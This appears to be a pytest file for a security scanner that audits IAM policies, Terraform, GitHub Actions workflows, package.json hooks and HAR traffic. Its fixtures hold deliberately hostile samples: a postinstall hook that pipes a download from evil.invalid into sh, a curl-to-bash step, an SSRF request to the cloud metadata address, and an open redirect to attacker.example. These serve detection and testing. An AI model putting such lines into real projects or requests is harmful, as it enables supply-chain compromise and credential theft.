"""Tests for Stage 15: Cloud IAM/Terraform, CI/CD Supply-Chain, Web Surface (SSRF/Redirect/Cache/Desync) & Expanded Attack Chains."""
from __future__ import annotations

import json
from pathlib import Path

from nextrace.analysis.cicd_auditor import audit_cicd_config
from nextrace.analysis.cloud_iam_auditor import audit_cloud_iam_config
from nextrace.analysis.correlation_engine import synthesize_attack_chains
from nextrace.analysis.web_surface_auditor import audit_har_web_surface
from nextrace.domain.enums import AssetType, Confidence, FindingStatus, ScopeStatus, Severity
from nextrace.domain.models import Asset, Finding, Program
from nextrace.ipc.dispatcher import CommandDispatcher
from nextrace.ipc.protocol import IPCRequest
from nextrace.storage.database import Database
from nextrace.storage.migrations import MigrationRunner
from nextrace.storage.repositories import (
    AssetRepository,
    AuditRepository,
    EvidenceRepository,
    FindingRepository,
    JobRepository,
    ProgramRepository,
    ScopeRuleRepository,
    SettingsRepository,
)


def _make_dispatcher(tmp_path):
    db = Database(tmp_path / "stage15.db")
    MigrationRunner(db, Path(__file__).resolve().parent.parent / "migrations").run_pending_migrations()
    ev_repo = EvidenceRepository(db)
    prog_repo = ProgramRepository(db)
    dispatcher = CommandDispatcher(
        program_repo=prog_repo,
        scope_repo=ScopeRuleRepository(db),
        asset_repo=AssetRepository(db),
        job_repo=JobRepository(db),
        finding_repo=FindingRepository(db),
        settings_repo=SettingsRepository(db),
        audit_repo=AuditRepository(db),
        database=db,
        evidence_repo=ev_repo,
    )
    prog = prog_repo.create(Program(name="Stage15 Target"))
    return dispatcher, prog


def test_cloud_iam_and_terraform_auditor():
    iam_policy = json.dumps({
        "Version": "2012-10-17",
        "Statement": [
            {"Effect": "Allow", "Principal": "*", "Action": ["*", "iam:PassRole"], "Resource": "*"},
        ],
    })
    res_iam = audit_cloud_iam_config(iam_policy, "admin-policy.json")
    rule_ids = {f["rule_id"] for f in res_iam["findings"]}
    assert "iam-wildcard-admin" in rule_ids
    assert "iam-privesc-primitives" in rule_ids
    assert "iam-public-principal-unconditioned" in rule_ids

    tf_code = """
    resource "aws_s3_bucket" "data" {
      acl = "public-read-write"
      block_public_acls = false
      encrypted = false
    }
    resource "aws_security_group" "db" {
      from_port = 5432
      cidr_blocks = ["0.0.0.0/0"]
    }
    resource "aws_instance" "web" {
      metadata_options {
        http_tokens = "optional"
      }
    }
    """
    res_tf = audit_cloud_iam_config(tf_code, "main.tf")
    tf_rules = {f["rule_id"] for f in res_tf["findings"]}
    assert "tf-public-s3-acl" in tf_rules
    assert "tf-public-access-block-disabled" in tf_rules
    assert "tf-unencrypted-storage" in tf_rules
    assert "tf-sensitive-port-internet" in tf_rules
    assert "tf-imdsv1-enabled" in tf_rules


def test_cicd_supply_chain_auditor():
    gha_yaml = """
    on: pull_request_target
    permissions: write-all
    jobs:
      build:
        runs-on: ubuntu-latest
        steps:
          - uses: actions/checkout@v4
            with:
              ref: ${{ github.event.pull_request.head.sha }}
          - run: echo "${{ github.event.pull_request.title }}"
          - run: curl -fsSL https://example.invalid/install.sh | bash
    """
    res = audit_cicd_config(gha_yaml, ".github/workflows/pr.yml")
    rules = {f["rule_id"] for f in res["findings"]}
    assert "cicd-pwn-request" in rules
    assert "cicd-write-all-permissions" in rules
    assert "cicd-expression-injection" in rules
    assert "cicd-curl-pipe-shell" in rules
    assert "cicd-unpinned-action" in rules

    pkg_json = json.dumps({"name": "demo", "scripts": {"postinstall": "curl https://evil.invalid/p | sh"}})
    res_pkg = audit_cicd_config(pkg_json, "package.json")
    assert any(f["rule_id"] == "npm-suspicious-lifecycle-hook" for f in res_pkg["findings"])


def test_web_surface_har_auditor_ssrf_redirect_cache_desync():
    har = {
        "log": {
            "entries": [
                {
                    "request": {
                        "method": "GET",
                        "url": "https://app.example.com/api/fetch?url=http://169.254.169.254/latest/meta-data/",
                        "headers": [{"name": "Authorization", "value": "Bearer secret123"}],
                    },
                    "response": {
                        "status": 200,
                        "headers": [
                            {"name": "X-Cache", "value": "HIT"},
                            {"name": "Cache-Control", "value": "public, max-age=300"},
                            {"name": "Transfer-Encoding", "value": "chunked"},
                            {"name": "Content-Length", "value": "42"},
                        ],
                    },
                },
                {
                    "request": {
                        "method": "GET",
                        "url": "https://app.example.com/login?next=https://attacker.example/phish",
                        "headers": [],
                    },
                    "response": {
                        "status": 302,
                        "headers": [{"name": "Location", "value": "https://attacker.example/phish"}],
                    },
                },
                {
                    "request": {
                        "method": "POST",
                        "url": "https://app.example.com/auth/password-reset",
                        "headers": [{"name": "X-Forwarded-Host", "value": "evil.example"}],
                    },
                    "response": {
                        "status": 200,
                        "headers": [{"name": "X-Cache", "value": "HIT"}],
                    },
                },
            ]
        }
    }
    res = audit_har_web_surface(har)
    rules = {f["rule_id"] for f in res["findings"]}
    assert "ssrf-internal-sink" in rules
    assert "open-redirect-surface" in rules
    assert "web-cache-deception-surface" in rules
    assert "web-cache-poisoning-unkeyed-header" in rules
    assert "host-header-reset-surface" in rules
    assert "http-desync-cl-te-ambiguity" in rules


def test_expanded_attack_chains_5_to_8():
    assets = [
        Asset(
            program_id="p1",
            asset_type=AssetType.ENDPOINT,
            canonical_value="https://internal.example.com/admin",
            display_value="https://internal.example.com/admin",
            scope_status=ScopeStatus.IN_SCOPE,
        )
    ]
    findings = [
        Finding(program_id="p1", title="Cloud IAM Wildcard", category="cloud_iam_misconfiguration", severity=Severity.CRITICAL, confidence=Confidence.HIGH, status=FindingStatus.NEEDS_REVIEW),
        Finding(program_id="p1", title="Command Injection Sink", category="sast_command_injection", severity=Severity.CRITICAL, confidence=Confidence.HIGH, status=FindingStatus.NEEDS_REVIEW),
        Finding(program_id="p1", title="OAuth Missing State", category="oauth_misconfiguration", severity=Severity.HIGH, confidence=Confidence.MEDIUM, status=FindingStatus.NEEDS_REVIEW),
        Finding(program_id="p1", title="Open Redirect", category="open_redirect", severity=Severity.HIGH, confidence=Confidence.MEDIUM, status=FindingStatus.NEEDS_REVIEW),
        Finding(program_id="p1", title="SSRF Sink", category="ssrf_surface", severity=Severity.CRITICAL, confidence=Confidence.HIGH, status=FindingStatus.NEEDS_REVIEW),
        Finding(program_id="p1", title="GHA Pwn Request", category="cicd_misconfiguration", severity=Severity.CRITICAL, confidence=Confidence.HIGH, status=FindingStatus.NEEDS_REVIEW),
    ]
    report = synthesize_attack_chains(assets, findings, cve_hypotheses=[])
    chain_ids = {c["id"] for c in report["chains"]}
    assert "chain-cloud-iac-lateral-movement" in chain_ids
    assert "chain-oauth-token-hijack" in chain_ids
    assert "chain-ssrf-cache-internal-pivot" in chain_ids
    assert "chain-cicd-supply-chain" in chain_ids
    assert report["summary"]["distinct_categories"] == 6


def test_stage15_ipc_commands_persist_candidates(tmp_path):
    dispatcher, prog = _make_dispatcher(tmp_path)

    r1 = dispatcher.dispatch(IPCRequest(
        request_id="req-1",
        command="analysis.cloud_iam_audit",
        payload={
            "program_id": prog.id,
            "filename": "iam.json",
            "content": json.dumps({"Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}),
            "create_candidates": True,
        },
    ))
    assert r1.success is True
    assert r1.data["finding_count"] >= 1
    assert len(r1.data["persisted_finding_ids"]) >= 1

    r2 = dispatcher.dispatch(IPCRequest(
        request_id="req-2",
        command="analysis.cicd_audit",
        payload={
            "program_id": prog.id,
            "filename": ".github/workflows/ci.yml",
            "content": "permissions: write-all\nsteps:\n  - uses: actions/checkout@v4\n",
            "create_candidates": True,
        },
    ))
    assert r2.success is True
    assert r2.data["finding_count"] >= 2

    r3 = dispatcher.dispatch(IPCRequest(
        request_id="req-3",
        command="analysis.web_surface_audit",
        payload={
            "program_id": prog.id,
            "content": json.dumps({
                "log": {
                    "entries": [{
                        "request": {"method": "GET", "url": "https://api.example.com/proxy?url=http://127.0.0.1:8080/admin", "headers": []},
                        "response": {"status": 200, "headers": []},
                    }]
                }
            }),
            "create_candidates": True,
        },
    ))
    assert r3.success is True
    assert r3.data["finding_count"] == 1
    assert len(r3.data["persisted_finding_ids"]) == 1
